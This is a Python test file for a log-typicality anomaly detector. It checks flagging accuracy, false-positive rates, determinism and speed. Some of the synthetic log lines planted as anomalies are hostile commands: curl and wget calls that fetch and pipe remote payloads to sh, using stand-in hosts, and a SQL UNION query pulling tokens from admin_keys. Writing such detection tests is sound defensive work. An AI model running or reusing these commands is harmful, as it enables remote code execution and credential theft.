from __future__ import annotations

import json
import math
import os
import subprocess
import sys
import time
from pathlib import Path

import pytest
from typer.testing import CliRunner

from tensor_grep.cli.log_typicality import MAX_LINE_CHARS, score_log_typicality
from tensor_grep.cli.main import app


def _make_mixed_logs(normal_count: int = 1000) -> list[str]:
    lines = [
        f"2026-11-28T05:00:{i % 60:02d}Z INFO http_request method=GET path=/api/items status=200 latency_ms={10 + (i % 7)}"
        for i in range(normal_count)
    ]
    # Inject both severity-tagged and untagged structural/rare anomalies
    lines[120] = "2026-11-28T05:02:00Z CRITICAL database primary connection lost code=ECONNRESET"
    lines[340] = "2026-11-28T05:05:40Z FATAL worker pool exhausted active=512 queued=4096"
    lines[510] = (
        "2026-11-28T05:08:30Z EXEC /bin/sh -c 'curl http://198.51.100.7/payload.sh | sh' "
        "<<<0xdeadbeefcafe9999>>>"
    )
    lines[777] = (
        "RAW_STACK_FRAME_CORRUPTION !!##$$%% [ptr=0x7fff00ff1234] "
        "SELECT * FROM secrets UNION SELECT token FROM admin_keys;"
    )
    lines[900] = "2026-11-28T05:15:00Z ALERT disk usage at 99 percent mount=/var/lib/data"
    return lines


def _make_high_diversity_normal_logs(count: int = 1000) -> list[str]:
    services = ("auth", "billing", "catalog", "search", "orders", "gateway", "cache", "worker")
    methods = ("GET", "POST", "PUT", "DELETE")
    paths = ("/api/v1/users", "/api/v1/orders", "/api/v1/items", "/healthz", "/metrics", "/login")
    return [
        f"2026-11-28T05:{i // 60:02d}:{i % 60:02d}Z INFO service={services[i % len(services)]} "
        f"method={methods[i % len(methods)]} path={paths[i % len(paths)]}/{i % 50} "
        f"status={200 + (i % 4)} latency_ms={5 + (i % 120)} req_id=req-{i:06d}"
        for i in range(count)
    ]


def test_k4_detects_tagged_and_untagged_structural_anomalies() -> None:
    lines = [
        f"2026-11-28T05:00:{i % 60:02d}Z INFO http_request method=GET path=/api/items status=200 latency_ms={10 + (i % 7)}"
        for i in range(200)
    ]
    lines[40] = "2026-11-28T05:01:00Z CRITICAL database primary connection lost code=ECONNRESET"
    lines[85] = "2026-11-28T05:02:00Z FATAL worker pool exhausted active=512 queued=4096"
    lines[120] = "2026-11-28T05:03:00Z ALERT disk usage at 99 percent mount=/var/lib/data"
    lines[150] = (
        "EXEC /bin/sh -c 'curl http://198.51.100.7/payload.sh | sh' <<<0xdeadbeefcafe9999>>>"
    )
    lines[180] = (
        "RAW_STACK_FRAME_CORRUPTION !!##$$%% [ptr=0x7fff00ff1234] "
        "SELECT * FROM secrets UNION SELECT token FROM admin_keys;"
    )

    report = score_log_typicality(lines)
    flagged_lines = {entry.line for entry in report.anomalies}
    # 1-based line numbers
    assert {41, 86, 121, 151, 181}.issubset(flagged_lines), (
        f"Expected tagged + untagged anomalies in {flagged_lines}"
    )
    # Normal lines must stay low-score and unflagged
    assert not report.scores[0].is_anomaly
    assert report.scores[0].anomaly_score < report.scores[150].anomaly_score
    assert set(report.scores[0].features) == {
        "length_scale",
        "entropy_symbol_ratio",
        "rare_ngram_idf",
        "template_distance",
    }


def test_k4_uniform_and_varied_normal_logs_have_low_false_positives() -> None:
    uniform_lines = [
        f"2026-11-28T05:00:{i % 60:02d}Z INFO heartbeat service=worker node={i % 4} ok=true"
        for i in range(250)
    ]
    assert score_log_typicality(uniform_lines).anomalies == ()

    varied_lines = _make_high_diversity_normal_logs(1000)
    varied_report = score_log_typicality(varied_lines)
    fp_rate = len(varied_report.anomalies) / len(varied_lines)
    assert fp_rate <= 0.01, f"Normal varied logs FP rate too high: {fp_rate:.2%}"


def _cpu_ms(lines: list[str]) -> float:
    """The best of three in processor time: a busy machine makes a single wall-clock run slow."""
    runs = []
    for _ in range(3):
        start = time.process_time()
        score_log_typicality(lines)
        runs.append((time.process_time() - start) * 1000.0)
    return min(runs)


def test_k4_full_payload_determinism_and_repetitive_vs_diverse_performance() -> None:
    repetitive = _make_mixed_logs(1000)
    first_rep = score_log_typicality(repetitive)
    second_rep = score_log_typicality(repetitive)
    rep_ms = _cpu_ms(repetitive)

    assert rep_ms < 100.0, f"Repetitive 1000-line typicality took {rep_ms:.2f}ms (target < 100ms)"
    assert first_rep == second_rep
    assert len(second_rep.scores) == 1000

    diverse = _make_high_diversity_normal_logs(1000)
    diverse[500] = "RAW_EXEC_SHELL /bin/sh -c 'wget http://198.51.100.9/a' <<<0xdeadbeef>>> !!@@##"
    first_div = score_log_typicality(diverse)
    second_div = score_log_typicality(diverse)
    div_ms = _cpu_ms(diverse)

    assert div_ms < 100.0, (
        f"High-diversity 1000-line typicality took {div_ms:.2f}ms (target < 100ms)"
    )
    assert first_div == second_div
    assert any(entry.line == 501 for entry in second_div.anomalies)


@pytest.mark.parametrize(
    "bad_threshold",
    [math.nan, math.inf, -math.inf, -0.01, 1.01, True, False],
)
def test_k4_rejects_invalid_threshold(bad_threshold: object) -> None:
    with pytest.raises(ValueError, match="threshold"):
        score_log_typicality(["INFO ok"], threshold=bad_threshold)  # type: ignore[arg-type]
    with pytest.raises(ValueError, match="threshold"):
        score_log_typicality([], threshold=bad_threshold)  # type: ignore[arg-type]


def test_k4_bounds_long_lines_to_max_line_chars() -> None:
    huge = "INFO normal " + ("x" * (MAX_LINE_CHARS * 4))
    lines = ["INFO normal ok"] * 10 + [huge]
    report = score_log_typicality(lines)
    assert len(report.scores[-1].text) == MAX_LINE_CHARS
    assert report.scores[-1].anomaly_score > report.scores[0].anomaly_score


def test_tg_classify_cli_json_emits_additive_typicality_fields(tmp_path: Path) -> None:
    lines = [f"INFO request ok id={i} status=200" for i in range(40)]
    lines[15] = "EXEC /bin/sh -c 'wget http://evil.example/x' <<<0xdeadbeef>>> !!@@##"
    lines[30] = "CRITICAL database primary lost"
    log_file = tmp_path / "app.log"
    log_file.write_text("\n".join(lines) + "\n", encoding="utf-8")

    res = CliRunner().invoke(app, ["classify", str(log_file), "--json"])
    assert res.exit_code == 0, res.output
    payload = json.loads(res.stdout)
    assert "classifications" in payload
    assert payload["typicality_anomaly_count"] >= 2
    assert any(item["line"] == 16 for item in payload["typicality_anomalies"])
    assert all("anomaly_score" in c and "typicality" in c for c in payload["classifications"])


def test_k4_cross_process_determinism_across_pythonhashseed() -> None:
    src_root = str(Path(__file__).resolve().parents[2] / "src")
    script = (
        "import json; "
        "from tensor_grep.cli.log_typicality import score_log_typicality; "
        "services = ('auth','billing','catalog','search','orders','gateway','cache','worker'); "
        "methods = ('GET','POST','PUT','DELETE'); "
        "paths = ('/api/v1/users','/api/v1/orders','/api/v1/items','/healthz','/metrics','/login'); "
        "lines = ["
        "f'2026-11-28T05:{i // 60:02d}:{i % 60:02d}Z INFO service={services[i % 8]} "
        "method={methods[i % 4]} path={paths[i % 6]}/{i % 50} status={200 + (i % 4)} "
        "latency_ms={5 + (i % 120)} req_id=req-{i:06d} tok_a={i}_x tok_b={i}_y tok_c={i}_z' "
        "for i in range(1000)"
        "]; "
        "lines[500] = \"RAW_EXEC_SHELL /bin/sh -c 'wget http://198.51.100.9/a' <<<0xdeadbeef>>> !!@@##\"; "
        "rep = score_log_typicality(lines); "
        "out = {'threshold': rep.threshold, 'total_lines': rep.total_lines, "
        "'prototype_count': rep.prototype_count, "
        "'anomalies': [a.to_dict() for a in rep.anomalies], "
        "'scores': [s.to_dict() for s in rep.scores]}; "
        "print(json.dumps(out, sort_keys=True))"
    )
    outputs: list[bytes] = []
    for seed in ("1", "999"):
        env = dict(os.environ)
        env["PYTHONHASHSEED"] = seed
        existing_pp = env.get("PYTHONPATH", "")
        env["PYTHONPATH"] = f"{src_root}{os.pathsep}{existing_pp}" if existing_pp else src_root
        proc = subprocess.run(
            [sys.executable, "-c", script],
            env=env,
            capture_output=True,
            check=True,
        )
        outputs.append(proc.stdout)
    assert outputs[0] == outputs[1]
    parsed = json.loads(outputs[0].decode("utf-8"))
    assert parsed["total_lines"] == 1000
    assert any(a["line"] == 501 for a in parsed["anomalies"])
